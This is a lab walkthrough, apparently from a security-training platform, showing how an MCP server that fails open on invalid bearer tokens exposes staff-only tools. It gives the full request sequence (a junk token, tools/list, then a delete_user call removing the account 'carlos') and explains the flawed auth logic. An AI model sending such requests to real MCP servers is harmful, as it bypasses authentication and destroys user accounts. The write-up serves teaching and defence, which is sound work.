# Lab 04 – MCP server authentication fails open

**Difficulty:** Apprentice  
**Category:** MCP Server Vulnerabilities  
**Goal:** Delete `carlos` by exploiting an MCP server that grants elevated access when token validation fails.

---

## Vulnerability

The MCP server uses `Authorization: Bearer <token>` for authentication. When the token lookup fails (invalid/unrecognised token), the server **fails open** — it grants access instead of returning 401. Worse, it grants **staff-level** access, exposing admin tools not shown to regular users.

| Auth state | `tools/list` result |
|-----------|---------------------|
| No header | 401 Unauthorized |
| Valid user token | 3 tools (products + account) |
| **Invalid token** | **5 tools — includes "Staff only" `list_users` and `delete_user`** |

---

## Exploit

No valid API key needed — any string works as the bearer token:

```
POST /mcp
Authorization: Bearer INVALIDTOKEN
Content-Type: application/json
Accept: application/json, text/event-stream
```

### Step 1 – Initialize
```json
{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"repeater","version":"1.0"}}}
```

### Step 2 – tools/list (reveals staff tools)
Response includes:
- `list_users` — "Staff only. Lists every customer account."
- `delete_user` — "Staff only. Permanently deletes a customer account."

### Step 3 – Delete carlos
```json
{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"delete_user","arguments":{"username":"carlos"}}}
```

Response: `"Deleted carlos"` — lab solved.

---

## Why This Happens

The server's auth logic probably does:
```
user = db.lookup(token)
if user is None:
    # intended: return 401
    # actual: falls through, defaults to staff context
```

A missing `return` or incorrect error handling causes the request to continue with elevated privileges when token lookup fails. This is the "fail open" anti-pattern — a security check that grants access on error instead of denying it.
